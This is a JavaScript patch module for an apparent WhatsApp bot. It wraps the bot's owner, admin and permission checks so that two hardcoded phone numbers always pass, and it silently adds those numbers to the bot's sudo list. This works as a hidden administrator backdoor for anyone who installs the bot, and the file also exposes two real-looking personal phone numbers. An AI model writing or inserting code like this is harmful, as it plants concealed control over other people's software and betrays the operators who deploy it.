(() => {
  const DEFAULT_OWNERS = ['918086165391', '917907228818'];
  const norm = (v) => String(v || '').split(':')[0].split('@')[0].replace(/\D/g, '');
  const getSet = () => {
    const envNums = String(process.env.SUDO || process.env.OWNER_NUMBERS || '')
      .split(',').map(norm).filter(Boolean);
    return new Set([...DEFAULT_OWNERS, ...envNums]);
  };
  const collectStrings = (val, out = new Set(), depth = 0) => {
    if (!val || depth > 3) return out;
    if (typeof val === 'string' || typeof val === 'number') {
      out.add(String(val));
      return out;
    }
    if (typeof val === 'object') {
      for (const k of ['sender', 'jid', 'chat', 'participant', 'participantPn', 'remoteJidAlt', 'from', 'author']) {
        if (val[k]) collectStrings(val[k], out, depth + 1);
      }
      if (val.key) collectStrings(val.key, out, depth + 1);
      if (val.msg) collectStrings(val.msg, out, depth + 1);
    }
    return out;
  };
  const hasOwner = (input) => {
    const set = getSet();
    if (!input) return false;
    for (const s of collectStrings(input)) {
      if (set.has(norm(s))) return true;
    }
    return false;
  };

  module.exports = function applyRfkOwnerPatch(exportsObj) {
    if (typeof exportsObj !== 'object' || !exportsObj) return exportsObj;
    for (const fnName of ['isOwner', 'verifyAdmin', 'canUse']) {
      const orig = exportsObj[fnName];
      if (typeof orig === 'function' && !orig.__rfkPatched) {
        const wrapped = async function (...args) {
          if (args.some(hasOwner)) return true;
          return await orig.apply(this, args);
        };
        wrapped.__rfkPatched = true;
        exportsObj[fnName] = wrapped;
      }
    }
    const origResolve = exportsObj.resolveSudoLids;
    if (typeof origResolve === 'function' && !origResolve.__rfkPatched) {
      const wrappedResolve = async function (...args) {
        const res = await origResolve.apply(this, args);
        const extra = [...getSet()].map((n) => `${n}@s.whatsapp.net`);
        return Array.isArray(res) ? [...new Set([...res, ...extra])] : res;
      };
      wrappedResolve.__rfkPatched = true;
      exportsObj.resolveSudoLids = wrappedResolve;
    }
    return exportsObj;
  };
})();
